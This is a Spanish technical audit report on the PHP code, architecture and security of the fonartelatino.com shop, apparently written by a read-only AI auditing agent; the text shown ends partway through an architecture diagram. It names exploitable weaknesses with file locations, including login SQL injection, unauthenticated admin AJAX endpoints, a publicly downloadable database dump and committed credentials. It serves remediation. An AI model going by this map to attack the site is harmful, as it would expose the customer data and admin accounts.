# DICTAMEN TÉCNICO — Auditoría de Código Fuente y Arquitectura
## Sitio web **Fonarte Latino** (`www.fonartelatino.com`)

> [!NOTE]
> **Nota de aislamiento y homologación (2026-12-26):** Este dictamen fue trasladado desde la raíz a `auditoria_tecnica/DICTAMEN_TECNICO.md` y aislado del acceso web mediante [`auditoria_tecnica/.htaccess`](.htaccess) (`Require all denied`). Su plan de ejecución rector consolidado es [`implementation_plan.md`](implementation_plan.md) (v3.1), complementado por [`plan_php8/IMPLEMENTATION_PLAN_PHP8_SEGURIDAD_FONARTE.md`](plan_php8/IMPLEMENTATION_PLAN_PHP8_SEGURIDAD_FONARTE.md).
>
> **Estado respecto al corte del 2026-10-21 (commit `d11be37`):** El cuerpo de este dictamen conserva íntegra la fotografía histórica de la auditoría estática. Posteriormente (2026-12-02, ver `../CHANGELOG.md`), se ejecutaron en el árbol local los parches bloqueantes de **Paso 0.4** (`PHP-001`, `PHP-002`, `PHP-003`, `PHP-006`, `MNT-007`) y la migración a **PHPMailer 6.12.0** con `lib/mailer.php` (**Paso 0.5**). Siguen pendientes las verificaciones en staging/DreamHost (0.1–0.3, 0.6–0.7) y las Etapas 1–5 (incluida la rotación de secretos de **SEC-001** a **SEC-004**).

---

## 1. Portada y metadatos de la auditoría

| Campo | Valor |
|---|---|
| **Documento** | Dictamen técnico de auditoría de código fuente, arquitectura y calidad de software |
| **Sistema auditado** | Catálogo musical y tienda en línea `www.fonartelatino.com` |
| **Repositorio analizado** | `C:\xampp\htdocs\www.fonartelatino.com` (copia de trabajo local) |
| **Remoto declarado** | `https://github.com/FonarteLatino/www.fonartelatino.com.git` |
| **Rama** | `develop` |
| **Commit analizado (HEAD)** | `d11be37519a17829e124762c3eb8e208d5e28de3` — 2026-07-22, *"Add basic auth protection and Phase 1 plan"* |
| **Antigüedad del repositorio** | Primer commit `fce2383` del 2019-03-12; 94 commits en `HEAD` |
| **Fecha de ejecución de la auditoría** | 2026-10-21, 01:19 (UTC−06:00) |
| **Tipo de auditoría** | Estática (revisión de código, configuración y artefactos). **Sin pruebas dinámicas** |
| **Auditor** | Agente auditor independiente (rol: arquitecto de software sénior / auditor técnico) |
| **Naturaleza** | Solo lectura. No se modificó código, configuración ni base de datos |
| **Entregable** | `auditoria_tecnica/DICTAMEN_TECNICO.md` (movido desde raíz el 2026-12-26) + evidencias en `auditoria_tecnica/evidencias/` |

### 1.1 Herramientas empleadas

| Herramienta | Versión / uso |
|---|---|
| PHP CLI | 8.2.12 (ZTS x64) — `php -l` sobre 358 archivos; sondas de `function_exists` y deprecaciones |
| Git | Inspección de ramas, historial, archivos rastreados, submodules |
| PowerShell 5.1 | Inventario, métricas agregadas, hashing, agregaciones por patrón |
| Búsqueda con expresiones regulares | Detección de sumideros SQL, XSS, AJAX, cargas de archivo, secretos |
| Lectura de artefactos | `.htaccess`, dump SQL, `README.md`, `CHANGELOG.md`, `implementation_plan.md` |
| Verificación HTTP puntual | `GET https://github.com/FonarteLatino/www.fonartelatino.com` → **HTTP 200 (repositorio público)** |
| Navegador / Lighthouse / Apache / MySQL | **No utilizados** (pila local detenida; ver §3) |

### 1.2 Alcance real de la inspección

- **Cobertura de lectura:** 100 % de los archivos PHP de la raíz (119), de los endpoints
  `ajax_*.php` y `js_*.php`, de las páginas administrativas, del flujo de compra, de los
  archivos de configuración y del dump de la base de datos.
- **Cobertura de herramientas:** lint sintáctico del 100 % de los archivos `.php` del árbol
  (358, incluidas librerías de terceros).
- **Fuera de alcance:** el interior de las plantillas de terceros (`Plantillas/`,
  `DistribucionDigital/`, `PHPMailer/`, `zebra_pagination/`, `font-awesome/`), el interior de
  los binarios y de los archivos `.xlsx`/`.docx`, y toda comprobación en tiempo de ejecución.

### 1.3 Limitaciones conocidas (resumen; detalle en §3)

1. Apache y MySQL locales están **detenidos**; no fue posible ejecutar la aplicación ni
   observar respuestas HTTP, encabezados, errores reales ni comportamiento del navegador.
2. El único esquema de base de datos disponible es un **dump parcial** (25 productos frente a
   1 517 carátulas en disco): no representa el volumen real de producción.
3. No se dispone de `php.ini`, de la configuración de Apache/Nginx del hosting ni del
   `MySQL` de producción; las conclusiones que dependen de esa configuración se marcan como
   **Probable** o **Pendiente de verificación**.
4. No se realizaron pruebas de penetración ni solicitudes contra el sitio en producción.

---

## 2. Resumen ejecutivo

### 2.1 Estado general

El sistema es un **monolito PHP procesal** de estilo *script-per-page*, generado originalmente
con herramientas tipo Dreamweaver, con HTML embebido, CSS en línea e interactividad basada en
jQuery 1.11 y `.load()`. No existe capa de aplicación, capa de acceso a datos, motor de
plantillas, enrutador, ni gestor de dependencias. Cada uno de los 119 archivos PHP de la raíz
resuelve por sí mismo la conexión, la consulta, la autorización y el renderizado.

El código **no está en un estado seguro ni en un estado ejecutable garantizado sobre PHP
moderno**. Ambas conclusiones están sostenidas por evidencia reproducible:

- **No ejecutable en PHP ≥ 7 (garantizado):** tres páginas centrales del sitio llaman a
  `mysql_free_result()`, función eliminada desde PHP 7 (`index.php:606`, `catalogo.php:355`,
  `otros.php:249,251`). La comprobación `function_exists('mysql_free_result')` sobre PHP 8.2
  devuelve `NO`. El home y el catálogo —las dos rutas comerciales principales— terminan en
  error fatal.
- **No seguro (garantizado):** el repositorio contiene, versionado en Git y en un remoto
  **público** (verificado HTTP 200), un archivo `pass .txt` con credenciales del panel de
  hosting, del servidor SQL en Azure, de cuentas de correo, de GitHub y de doble factor.
  Además, el dump completo de la base de datos —con usuarios administradores y contraseñas
  en texto plano— es descargable por HTTP.

### 2.2 Fortalezas reales (lo que conviene conservar)

1. **El modelo de dominio está resuelto y es rico:** 24 tablas cubren catálogo físico,
   productos alternativos (tallas/otros), cupones, envíos por región, carrito, pedidos,
   direcciones y usuarios. El diccionario del `README.md` es detallado y correcto en lo esencial.
2. **La paginación del catálogo está implementada correctamente en lo conceptual:** usa
   `LIMIT` en SQL y la librería Zebra (`catalogo.php:58-90`, `:115-147`), evitando volcar todo
   el catálogo al navegador.
3. **Existe un control de acceso administrativo homogéneo:** las 19 páginas de administración
   incluyen el mismo bloque `isAuthorized()` y verifican `$_SESSION['MM_Username_Panel']`
   (p. ej. `admin_home.php:9-42`). Es un patrón único y consistente, replicado por igual.
4. **Existe un mecanismo de mensajes flash** centralizado por código de alerta
   (`alertas.php` con `switch`, consumido por `pinta_alerta.php`), lo que evita reflejar texto
   libre del usuario en ese punto concreto.
5. **La protección perimetral básica existe y está activa:** el `.htaccess` fuerza HTTPS con
   `301` (`:37-38`) y `AddDefaultCharset UTF-8` (`:1`).
6. **El negocio ya documentó su propio diagnóstico:** `CHANGELOG.md` y `implementation_plan.md`
   reconocen el monolito, la ausencia de *prepared statements* y el riesgo de credenciales en
   claro. La organización no está ciega ante el problema; lo que falta es ejecución.
7. **La separación física de secretos «por comentario» demuestra intención** de no mezclar
   entornos (`Connections/conexion.php` con bloques local/prueba/producción).

### 2.3 Riesgos más relevantes (ordenados por impacto)

| # | Riesgo | Consecuencia potencial |
|---|---|---|
| 1 | Credenciales y secretos en repositorio público (`pass .txt`, `conexion.php`, `configuraciones_email.php`, claves reCAPTCHA) | Toma de control del hosting, de la base de datos de producción y de las cuentas de correo; suplantación de identidad corporativa |
| 2 | Dump completo de base de datos descargable por HTTP (`script_BD/fonartecommerce.sql`) | Exfiltración de datos personales de clientes y de credenciales de administración |
| 3 | Inyección SQL en el *login* administrativo (`login.php:57`) y en ~45 puntos de concatenación | *Bypass* total de autenticación, lectura/alteración de toda la base de datos |
| 4 | Endpoints AJAX administrativos sin autenticación (`ajax_contenido_*.php`) | Cualquier visitante anónimo puede borrar productos, editar precios y géneros, y aprobar pedidos |
| 5 | Contraseñas en texto plano y manipulación del precio del carrito | Fraude económico directo y compromiso de cuentas |
| 6 | XSS almacenado de cliente hacia administrador | Secuestro de la sesión del administrador desde el formulario público de registro |

### 2.4 Problemas confirmados frente a aspectos pendientes

- **Confirmados con evidencia directa:** 85 hallazgos (código, configuración, artefactos y
  pruebas de herramientas reproducibles).
- **Probables (falta una comprobación de entorno):** 4 hallazgos — endurecimiento de cookies,
  exposición de `.git`, cabeceras de seguridad y efecto real de la ausencia de compresión.
- **Pendientes de verificación:** 2 hallazgos — tratamiento HTTP del 404 y comportamiento del
  foco/contraste en navegador.

### 2.5 ¿Es viable la arquitectura actual?

**Sí, para estabilizar y para evolucionar de forma incremental; no, si se pretende mantener
sin intervención.** El sistema no necesita una reescritura: necesita (a) contención de
seguridad inmediata, (b) eliminación de las llamadas que impiden ejecutarse en PHP 8,
(c) una capa mínima compartida (conexión, escapado, autenticación, CSRF) y (d) índices en la
base de datos. Con esas cuatro intervenciones el monolito puede seguir operando y sirviendo
tráfico mientras se modulariza por módulos.

**No existe evidencia en el repositorio que justifique una migración tecnológica completa**
(reescritura en framework o SPA). Las plantillas React/Laravel presentes en `Plantillas/` son
andamiajes de terceros sin integración: no hay rutas, controladores ni vistas que las conecten
con el negocio. Migrar hoy trasladaría la misma lógica sin resolver los defectos de fondo.

### 2.6 Prioridades recomendadas

1. **Fase 0 (horas/días):** rotar todas las credenciales expuestas, privatizar el repositorio,
   retirar del árbol público los archivos sensibles y el dump, y cerrar los endpoints sin
   autenticación.
2. **Fase 1:** corregir los defectos que impiden ejecutar en PHP 8 y las inyecciones SQL del
   *login* y del flujo de compra.
3. **Fase 2:** índices y tipos de dato, optimización de imágenes, caché HTTP.
4. **Fase 3-4:** capa compartida, pruebas, SEO, accesibilidad y observabilidad.

---

## 3. Alcance y limitaciones

### 3.1 Qué se auditó

| Área | Cobertura | Evidencia |
|---|---|---|
| Estructura y componentes | Completa | Inventario de 4 685 archivos (776.9 MB), extensiones, directorios |
| Código PHP (raíz) | Completa (119 archivos / 21 890 líneas) | Lectura dirigida + métricas agregadas |
| Endpoints AJAX | Completa (12 archivos; 11 funcionales y 1 stub vacío) | Lectura íntegra de los relevantes |
| Flujo de compra | Completa | `producto_detalle.php` → `carrito.php` → `ajax_contenido_selecciona_dir.php` → `pago.php` |
| Autenticación (admin y cliente) | Completa | `login.php`, `cuenta.php`, `salir*.php`, guardas `isAuthorized` |
| Base de datos | Esquema completo del dump; consultas por muestreo exhaustivo | `script_BD/fonartecommerce.sql` |
| JavaScript/jQuery | Completa en `js/` y en los bloques embebidos | 15 archivos + bloques `<script>` |
| CSS | Completa en `css/` y en los generadores `estilos*.php` | 9 hojas + 2 generadores |
| Configuración Apache | Completa (`.htaccess`, `htaccess`) | Lectura íntegra |
| Secretos | Completa (barrido por patrones) | §11.9 |

### 3.2 Qué **no** se pudo auditar y por qué

| Aspecto | Motivo | Cómo verificarlo |
|---|---|---|
| Comportamiento en ejecución (errores reales, tiempos, estado HTTP) | Apache y MySQL locales detenidos; arrancarlos modificaría el entorno y no fue autorizado | Levantar la pila en un entorno de pruebas con copia de la BD y ejecutar la batería de §22 |
| Métricas de rendimiento (LCP, TTFB, peso transferido) | Requiere navegador y servidor en ejecución | Lighthouse/WebPageTest contra *staging*, con y sin caché |
| Esquema completo de producción | El dump es parcial (25 productos) | `SHOW CREATE TABLE` sobre una réplica de solo lectura |
| Planes de ejecución reales | Sin acceso a MySQL | `EXPLAIN` / `EXPLAIN ANALYZE` sobre las 12 consultas críticas |
| Configuración PHP/Apache del hosting | No está en el repositorio | Panel de DreamHost: `php.ini`, `display_errors`, `session.*`, módulos |
| Vulnerabilidades de dependencias con CVE | Sin escáner de dependencias instalado; versiones inferidas por firma | `composer audit`, `npm audit`, OSV sobre los árboles de `Plantillas/` |
| Accesibilidad conforme a WCAG | Requiere navegador, árbol de accesibilidad y medición de contraste | axe DevTools, pauta WCAG 2.2 AA, pruebas con lector de pantalla |
| Estado del repositorio remoto en el momento del despliegue | Sin acceso al servidor | Comparar `HEAD` desplegado con `git rev-parse` |

### 3.3 Advertencia metodológica

Este dictamen es **exclusivamente estático**. Cuando se afirma que algo «ocurrirá» en
ejecución (por ejemplo, un error fatal por `mysql_free_result`) se indica la prueba que lo
sostiene (T3 de `evidencias/RESULTADOS_HERRAMIENTAS.md`). Cuando la conclusión depende de
configuración no visible, el hallazgo se marca como **Probable** o **Pendiente de verificación**
y se describe la comprobación necesaria.

---

## 4. Metodología y herramientas utilizadas

### 4.1 Fases ejecutadas

| Fase | Actividad | Resultado |
|---|---|---|
| 1 | Reconocimiento e inventario del repositorio | §5 y §6 |
| 2 | Reconstrucción de la arquitectura por referencias e inclusiones | §7 |
| 3 | Análisis de PHP (estructura, entradas, errores, compatibilidad) | §8 |
| 4 | Análisis de JS/jQuery/AJAX y trazas de extremo a extremo | §9 |
| 5 | Análisis de base de datos (esquema, tipos, índices, consultas) | §10 |
| 6 | Revisión de seguridad estática por categoría (18 ejes) | §11 |
| 7 | Rendimiento: activos, consultas, caché | §12 |
| 8 | CSS, interfaz y accesibilidad heurística | §13 |
| 9 | SEO técnico verificable en código | §14 |
| 10 | Mantenibilidad, dependencias, pruebas y operación | §15-§17 |

### 4.2 Pruebas ejecutadas (reproducibles)

| ID | Prueba | Comando | Resultado |
|---|---|---|---|
| T1 | Lint sintáctico integral | `php -l` sobre 358 archivos | 355 OK / **3 errores** |
| T2 | Comprobación causal de etiquetas cortas | `php -d short_open_tag=1 -l admin_ver_producto_otro.php` | Sin errores con `On` ⇒ causa confirmada |
| T3 | Existencia de funciones en PHP 8.2 | sonda `function_exists()` | `mysql_*` y `get_magic_quotes_gpc`: **no existen** |
| T4 | Deprecaciones | invocación de `utf8_encode/decode` con `E_ALL` | `Deprecated: Function utf8_decode() is deprecated` |
| T5 | Alcanzabilidad de `mysql_*` | análisis de bloques `function_exists` y comentarios | 5 sitios ejecutables, resto muerto |
| T6 | Exposición del remoto | `GET` a la URL del repositorio | **HTTP 200** |
| T7 | Archivos rastreados por Git | `git ls-files --error-unmatch` | 8 archivos sensibles rastreados |
| T8 | Historial del archivo de credenciales | `git log -- <archivo>` | 5 commits, desde 2019 |
| T9 | Métricas agregadas | conteos por patrón | §15, §12 |
| T10 | Estructura del dump | extracción de `CREATE TABLE` / `ALTER TABLE` | 0 FK, 0 índices secundarios |

### 4.3 Regla de clasificación aplicada

- **Confirmado** — observado directamente en el código, la configuración o una prueba ejecutada.
- **Probable** — indicios sólidos; falta una comprobación de entorno (servidor o `php.ini`).
- **Pendiente de verificación** — aspecto identificado que no puede resolverse estáticamente.
- **No observado** — se buscó y no se encontró evidencia; **no** implica ausencia de riesgo.

---

## 5. Inventario tecnológico

### 5.1 Stack real verificado

| Capa | Tecnología | Versión / evidencia |
|---|---|---|
| Servidor web | Apache con `mod_rewrite` | `.htaccess:10` (`RewriteEngine on`); destino declarado DreamHost |
| Lenguaje | PHP procesal, sin framework ni autoload | 119 archivos raíz; 0 `namespace`, 0 `use`, 0 `spl_autoload_register` |
| Acceso a datos | `mysqli_*` procesal | 68 archivos incluyen `Connections/conexion.php`; 0 sentencias preparadas |
| Base de datos | MySQL / MariaDB, `InnoDB`, `fonartecommerce` | Dump `script_BD/fonartecommerce.sql` |
| Plantillas | HTML embebido en PHP; sin motor de plantillas | `include("menu.php")`, `include("pie.php")` |
| CSS | Bootstrap 3.3.6 + hojas propias + `<style>` generado por PHP | `css/`, `estilos.php` |
| JavaScript | jQuery 1.11.1 + JS propio; sin *bundler* | `js/jquery.js`, `js/*.js` |
| AJAX | jQuery `.load()` y `XMLHttpRequest` | 19 llamadas `.load()`; 1 `XMLHttpRequest` en `js/ticket_handler.js` |
| Correo | PHPMailer **5.2.16** (EOL) | `PHPMailer/VERSION`, `class.phpmailer.php` |
| Captcha | reCAPTCHA v2 vía `file_get_contents` | `procesa.php:11`, `registrate_procesa.php:53` |
| Paginación | Zebra_Pagination | `zebra_pagination/` |
| Control de versiones | Git + GitHub (**público**) | `git remote -v`; verificación HTTP 200 |
| Composer / npm | **Ausentes en la aplicación** | solo dentro de librerías y plantillas |
| Pruebas / CI / lint | **Ausentes** | 0 archivos de test, 0 workflows, 0 configuración de estilo |

### 5.2 Diferencias con la descripción inicial y con la documentación del proyecto

La descripción de partida (PHP, HTML generado por PHP, CSS plano, JS, jQuery, AJAX en el
panel) **se confirma**. Sin embargo, el `README.md` describe una arquitectura objetivo que
**no existe** en el repositorio. Es un hallazgo de documentación relevante (ARC-004):

| Elemento declarado en `README.md` | ¿Existe? | Evidencia |
|---|---|---|
| `includes/db.php`, `csrf.php`, `head_meta.php`, `analytics.php`, `config_sitio.php`, `image_processor.php` | **No** — `includes/` está **vacía** (0 archivos) | `Get-ChildItem includes -Recurse` → 0 |
| `api/carrito_add.php`, `api/carrito_remove.php`, `api/pedido_update_status.php` | **No** — el directorio `api/` no existe | `Test-Path api` → `False` |
| `sitemap_generator.php`, `streaming_redirect.php`, `robots.txt` | **No** | `Test-Path` → `False` |
| `bin/check_streaming_links.php`, `bin/cleanup_carrito.php` | **No** — `bin/` solo contiene `contact_me.php` | listado de `bin/` |
| `admin_pedidos_dashboard.php`, `admin_branding.php` | **No** | `Test-Path` → `False` |
| `js/cart.js`, `js/valida_registro.js` | `valida_registro.js` **sí**; `cart.js` **no** | listado de `js/` |
| PHP «7.4 – 8.1» | **Incompatible** con el código (ver PHP-001, PHP-002, MNT-007) | T1 y T3 |
| «Uso de Prepared Statements en todo el sitio» | **0 consultas preparadas** | conteo T7 |
| «Token CSRF en cada formulario POST» | **0 tokens CSRF** | conteo §11.3 |
| CHANGELOG afirma «contraseñas … en texto claro dentro del código fuente comentado y en archivos `.txt`» | **Confirmado y aún presente** | SEC-001, SEC-002, SEC-008 |

> Conclusión de §5.2: la documentación del proyecto describe el **destino**, no el **presente**.
> Cualquier planificación basada en el `README.md` como estado actual induciría a error.

---

## 6. Estructura del repositorio

### 6.1 Volumen

| Métrica | Valor |
|---|---|
| Archivos totales (sin `.git`) | 4 685 |
| Tamaño total | 776.9 MB |
| Directorio `.git` | ~1 115 MB (**dentro del webroot**) |
| Archivos `.php` | 342 en el árbol · 119 en la raíz |
| Hojas de estilo `.css` | 116 (9 en `css/`) |
| Archivos `.js` | 141 (15 en `js/`) |
| Imágenes `.jpg/.jpeg/.png` | 1 970 (703 MB) |
| Dumps `.sql` | 2 (uno real de 2.27 MB) |

### 6.2 Directorios principales

| Directorio | Contenido | Valoración |
|---|---|---|
| `Connections/` | Única configuración de conexión (`conexion.php`) + `_notes/dwsync.xml` | **Crítico**: credenciales versionadas |
| `includes/` | **Vacía** | Prevista en el plan, nunca implementada |
| `css/` | 9 hojas: Bootstrap (CSS y min), `style.css`, `modern-business.css`, `tarjeta.css`, 3 de Firelink | 3 sin uso |
| `js/` | 15 archivos: jQuery 1.11.1, Bootstrap, validadores, `ticket_handler.js` | `funciones.js`, `prueba.js`, `js/index.php` inservibles |
| `img/` | 1 671 archivos, 663 MB; `caratulas/` con 1 517 | Sin variantes ni optimización |
| `script_BD/` | `fonartecommerce.sql` (2.27 MB) + `index.php` que solo redirige | **Crítico**: dump público |
| `PHPMailer/` | 129 archivos, versión 5.2.16 | Obsoleta e incompatible con PHP 8 |
| `zebra_pagination/` | 21 archivos | Correcta y en uso |
| `font-awesome/` | 33 archivos, versión 4.x | Obsoleta pero funcional |
| `lib/`, `DistribucionDigital/lib/` | **Copia duplicada** de la misma biblioteca de plantilla (29 archivos cada una) | Redundancia |
| `Plantillas/` | 2 442 archivos (59.7 MB): 9 plantillas de terceros, incluida una app Laravel completa (`newFonarte/`) y dos andamiajes React | Ruido sin integración |
| `mail/`, `newsLetter/`, `KatyFiles/`, `tablas_dinamicas/`, `bin/` | Restos de maquetas y utilidades | Sin función en el sitio actual |

### 6.3 Archivos relevantes que no encajan en la estructura esperada

| Archivo | Problema |
|---|---|
| `pass .txt` | Credenciales en claro, versionadas y públicas (SEC-001) |
| `implementation_plan.md`, `implementation_plan_fase1.md`, `implementation_plan_v2.md`, `CHANGELOG.md`, `README.md` | Documentación interna servida por HTTP (SEC-023) |
| `Analisis Belive.xlsx`, `Analisis Orchard.xlsx`, `Comparativa Belive VS Orchard.xlsx`, `Actividades Allan.xlsx`, `Tablas Youtube.xlsx`, `Videos (1).xlsx`, `Copia de Videos (1).xlsx`, `etiquetas videos Orchard` | Datos de negocio expuestos por HTTP (SEC-023) |
| `Documento_Ejecutivo_Modernizacion_Fonarte_Latino.docx` | Documento ejecutivo en el webroot, no versionado |
| `*_RESPALDO*.php`, `*_respaldo*.php` (6 archivos) | Copias de seguridad inline en producción (MNT-004) |
| `prueba.php`, `pruebas.php`, `blank.php`, `blank_2.php`, `sdss.php`, `p.php`, `version.php`, `valida_psw.php`, `funciones.js` | Código de prueba/andamiaje en el webroot (MNT-004) |
| `googleb52e434f43c94bcd.html` | Verificación de Google Search Console |
| `.DS_Store` (×4), `_notes/dwsync.xml` | Metadatos de sistema operativo y de Dreamweaver |
| `htaccess` (sin punto) | Duplicado del `.htaccess`, servible como texto plano |
| `5.6` | Submódulo Git **roto** (gitlink `160000` sin `.gitmodules`) |
| `favicon.ico`, `favicon.gif` | **0 bytes** ambos |

### 6.4 Configuraciones y artefactos buscados

| Artefacto | ¿Existe? | Observación |
|---|---|---|
| `composer.json` / `composer.lock` (raíz) | **No** | Solo dentro de librerías y plantillas |
| `package.json` (raíz) | **No** | Solo en `Plantillas/*react*` y `newFonarte` |
| `.env` | **No** | Solo `Plantillas/newFonarte/.env.example` |
| `php.ini` propio | **No** | Configuración delegada al hosting |
| Configuración Apache/Nginx | Solo `.htaccess` (42 líneas) | Sin compresión, caché ni cabeceras de seguridad |
| `.htpasswd` | **No** | Referenciado y comentado en `.htaccess:5-8` |
| Scripts SQL / migraciones | 1 dump, **sin migraciones versionadas** | Sin control de evolución del esquema |
| Documentación | `README.md`, `CHANGELOG.md`, 3 planes | Divergentes entre sí |
| Pruebas automatizadas | **0** | — |
| Configuración de despliegue | **Ausente** (solo instrucciones FTP en `README.md`) | OPS-001 |
| Tareas programadas | **Ausentes** (`bin/` sin scripts de cron reales) | OPS-005 |
| Herramientas de calidad | **Ausentes** (sin PHPUnit, PHPStan, ESLint, Prettier) | MNT-003 |

---

## 7. Arquitectura actual y diagrama

### 7.1 Punto de entrada y despacho de solicitudes

No hay *front controller*. **Cada URL apunta directamente a un archivo** mediante
`mod_rewrite` (`.htaccess:10-34`) o al archivo físico. El «enrutador» es Apache con reglas
planas:

```
^index?$                  -> index.php
^catalogo?$               -> catalogo.php
^panel-admin?$            -> login.php
^producto_detalle/([0-9]+) -> producto_detalle.php?id_producto=$1
^firelink/([0-9]+)         -> firelinkPlantilla.php?id_producto=$1
```

Observaciones con impacto:

- Las expresiones **no están ancladas al final** (`$` ausente en las reglas con ID, `.htaccess:30-34`),
  por lo que `/producto_detalle/5/<cualquier-texto>` resuelve al mismo producto: **variantes
  infinitas de la misma URL** (SEO-004).
- `^index?$` hace que el `x` sea opcional: `inde`, `index` y `index.php` son válidos.
- No existen reglas de 404 ni de bloqueo de directorios sensibles (`Connections/`, `script_BD/`, `.git`).

### 7.2 Flujo de una solicitud típica de página pública

```
Navegador
  → Apache (.htaccess, reescritura + 301 a HTTPS)
    → pagina.php
        1. require_once('Connections/conexion.php')       (conexión mysqli global)
        2. [ si aplica ] require rutas_absolutas.php      (URL base por entorno)
        3. mysqli_select_db() + mysqli_query( SQL concatenado )
        4. mysqli_fetch_assoc() + do/while  →  echo de valores SIN escapar
        5. include("menu.php")  → include_once("estilos.php")  (CSS inline)
        6. include("pie.php")   → include_once("rutas_absolutas.php")
        7. <script src="js/jquery.js"> + <script src="js/bootstrap.min.js">
        8. [ opcional ] mysqli_free_result()  →  FATAL en PHP ≥ 7
    → HTML generado en servidor (sin caché)
```

### 7.3 Acceso a datos

- **Único punto de configuración:** `Connections/conexion.php`, incluido por **68 archivos**.
  Define cuatro variables globales (`$hostname_conexion`, `$database_conexion`,
  `$username_conexion`, `$password_conexion`) y crea `$conexion` con `mysqli_connect`.
- **Selección de base de datos redundante:** `mysqli_select_db($conexion, $database_conexion)`
  se invoca más de un centenar de veces en el cuerpo de las páginas, pese a que la base ya
  podría fijarse en el `connect`.
- **Sin capa de repositorio:** cada página escribe SQL propio. La duplicación de consultas es
  masiva (el bloque de 22 columnas de `productos` aparece idéntico en `index.php:36-65`,
  `:74-103`, `:111-140`, `:148-177`, y una quinta variante en `catalogo.php:64-90`).
- **Sin transacciones:** verificado 0 usos de `START TRANSACTION`/`commit`/`rollback`. El alta
  de un pedido escribe en `pedido`, `pedido_productos` y `cupon` en sentencias independientes
  (`ajax_contenido_selecciona_dir.php:177-297`), de modo que un fallo intermedio deja el pedido
  inconsistente.

### 7.4 Autenticación y autorización

**Administración (implementada y homogénea):**

```
login.php
  ├─ SELECT * FROM usuarios WHERE usr='…' AND psw='…'   ← concatenación (SEC-006)
  ├─ $_SESSION['MM_Username_Panel'] = $loginUsername
  ├─ $_SESSION['USUARIO'] = fila completa del usuario
  └─ redirección por <script>window.location</script>

admin_*.php (16 archivos) + analytic.php, bienvenida.php, estampa.php = 19 protegidas
  ├─ session_start() → require conexion.php
  ├─ function isAuthorized()  (replicada 22 veces)
  └─ if (!isset($_SESSION['MM_Username_Panel']) || !isAuthorized(...)) → redirección a login.php
```

**Clientes de la tienda:**

```
cuenta.php:67   SELECT * FROM usuarios_ecommerce WHERE email=%s AND psw=%s   ← sin escapado (SEC-007)
cuenta.php:84   $_SESSION['USUARIO_ECOMMERCE'] = fila completa (incluye psw en claro)

direcciones_envio.php:41  guarda con $_SESSION['MM_Username_Ecommerce']   ← patrón correcto (cliente)
```

> **Precisión verificada:** el bloque de guarda aparece en **22 archivos** (19 administrativos más
> `direcciones_envio.php`, `blank.php` y `sdss.php`). `direcciones_envio.php` es el único de ellos
> que aplica la variante de cliente (`MM_Username_Ecommerce`) y lo hace **correctamente**: es el
> patrón que debe replicarse para toda página de la tienda que requiera sesión.

**Debilidades estructurales del modelo de autorización:**

1. `isAuthorized()` recibe `$MM_authorizedUsers = ""` y, con la lógica de Dreamweaver, **cualquier
   usuario autenticado resulta autorizado**: no hay roles ni niveles efectivos
   (`admin_home.php:9-33`). El campo `usuarios.nivel` existe en la base y **no se usa**.
2. **Los endpoints AJAX administrativos no ejecutan ninguna comprobación.** De 12 archivos
   `ajax_contenido_*.php`, solo 2 (`ajax_contenido_selecciona_dir.php` y su respaldo) tocan
   `$_SESSION['USUARIO_ECOMMERCE']`; **ninguno** verifica `MM_Username_Panel`. Es decir: la
   guarda existe en las páginas que *muestran* los modales, pero **no** en los endpoints que
   *ejecutan* las escrituras (SEC-009).
3. No hay separación entre «estar autenticado» y «estar autorizado» para cada operación.

### 7.5 Manejo de errores

**No existe.** El patrón dominante es:

```php
mysqli_query($conexion, $sql) or die(mysqli_error($conexion));
```

Con **267 ocurrencias**. Consecuencias: se expone el mensaje del motor en la respuesta, se
interrumpe el renderizado a mitad de página y no queda rastro en ningún registro
(`error_log()`: 0 usos).

### 7.6 Configuración de ambientes

Se resuelve **editando código comentado**:

- `Connections/conexion.php`: tres bloques (local, prueba, producción) que se comentan y
  descomentan; los bloques de prueba y producción **contienen las credenciales reales**.
- `rutas_absolutas.php`: `$ruta_absoluta` con la URL base, también por comentarios.

Riesgo directo: el despliegue depende de una edición manual correcta y de **no** subir por error
el archivo con credenciales del entorno equivocado. No hay mecanismo de variables de entorno.

### 7.7 Componentes compartidos por varias páginas

| Componente | Archivo | Consumidores |
|---|---|---|
| Conexión a BD | `Connections/conexion.php` | 68 archivos |
| Menú público (incluye el CSS inline) | `menu.php` → `estilos.php` | Todas las páginas públicas |
| Pie de página | `pie.php` | Páginas públicas |
| Menú administrativo | `menu_admin.php` → `estilos.php` | Páginas de administración |
| Mensajes flash | `alertas.php` + `pinta_alerta.php` | ~30 páginas |
| URL base | `rutas_absolutas.php` | 29 archivos |
| Escapado SQL | `GetSQLValueString()` **definida 66 veces** | Prácticamente todas |
| Guarda de autorización | `isAuthorized()` **definida 22 veces** | Administración |

### 7.8 Evaluación del patrón arquitectónico

El sistema es una **combinación de scripts independientes con utilidades copiadas**. No es MVC,
no es modular y no es por capas; tampoco es un caso de «micro-framework implícito».

**No se considera deficiente por no usar un framework.** Para el tamaño funcional real
(catálogo + carrito + pedidos + administración) una arquitectura de scripts podría ser
razonable si existiera una capa mínima compartida. El problema no es la ausencia de MVC, sino:

1. la **duplicación estructural** (66 copias de la misma función, 22 de otra);
2. la **ausencia de una capa de datos** que impida la concatenación;
3. la **ausencia de una capa de autorización** reutilizable, que ya provocó que los endpoints
   AJAX quedaran sin protección;
4. el **flujo por redirección de JavaScript** (87 usos de `window.location`), que impide
   separar la lógica de la presentación.

La estructura **no es apropiada para el tamaño de la operación** (catálogo de ~1 500 discos,
comercio electrónico con datos personales) porque no ofrece los dos controles que un e-commerce
necesita de forma no negociable: **validación centralizada de entrada** y **autorización
verificable por operación**.

### 7.9 Diagrama de la arquitectura actual

Componentes y relaciones verificados en el código. Las relaciones marcadas como *inferidas*
no pueden confirmarse sin el servidor de producción.

```mermaid
flowchart TB
    subgraph Cliente["Navegador"]
        B1["HTML generado por PHP"]
        B2["jQuery 1.11.1<br/>js/jquery.js"]
        B3["Bootstrap 3.3.6"]
        B4["Validadores JS<br/>valida_registro.js, valida_direccion_nueva.js"]
    end

    subgraph Apache["Apache + .htaccess"]
        R1["mod_rewrite<br/>.htaccess:10-34"]
        R2["301 a HTTPS<br/>.htaccess:37-38"]
        R3["Sin reglas de 404<br/>sin bloqueo de directorios"]
    end

    subgraph PHP["Monolito PHP — 119 archivos raíz"]
        P1["Páginas públicas<br/>index.php, catalogo.php,<br/>producto_detalle.php, generos.php"]
        P2["Carrito y checkout<br/>carrito.php, cuenta.php,<br/>pago.php, pago_bancario.php"]
        P3["Administración (22)<br/>admin_*.php<br/>guarda isAuthorized()"]
